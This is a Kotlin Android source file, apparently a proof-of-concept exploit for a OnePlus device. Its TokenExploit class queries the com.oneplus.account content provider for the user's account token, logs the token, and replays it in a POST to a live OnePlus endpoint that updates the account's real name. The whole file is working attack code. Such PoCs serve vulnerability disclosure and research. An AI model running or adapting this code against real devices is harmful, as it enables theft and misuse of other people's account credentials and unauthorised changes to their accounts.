package com.example.onepluspoc

import android.content.ContentResolver
import android.content.Context
import android.net.Uri
import android.os.Bundle
import android.util.Log
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody

class TokenExploit {
    private val TAG = "OnePlusPoC"

    fun stealAndReplay(context: Context, arg: String?, extras: Bundle?, body: RequestBody) {
        val cr: ContentResolver = context.contentResolver
        val AUTHORITY_URI: Uri = Uri.parse("content://com.oneplus.account.provider.open")
        val out = cr.call(AUTHORITY_URI, "get_account_oneplus_token", arg, extras)
        if (out == null) {
            Log.d(TAG, "get_account_oneplus_token failed")
        } else {
            val token = out.getString("token")
            if (token != null) {
                Log.d(TAG, token)
                val client = OkHttpClient()
                val request = Request.Builder()
                    .url("https://uc-client-fr.oneplus.com/uc/v1/user-info/update-real-name")
                    .post(body)
                    .addHeader("X-Token", token)
                    .build()
                val response = client.newCall(request).execute()
            } else {
                Log.d(TAG, "failed")
            }
        }
    }
}
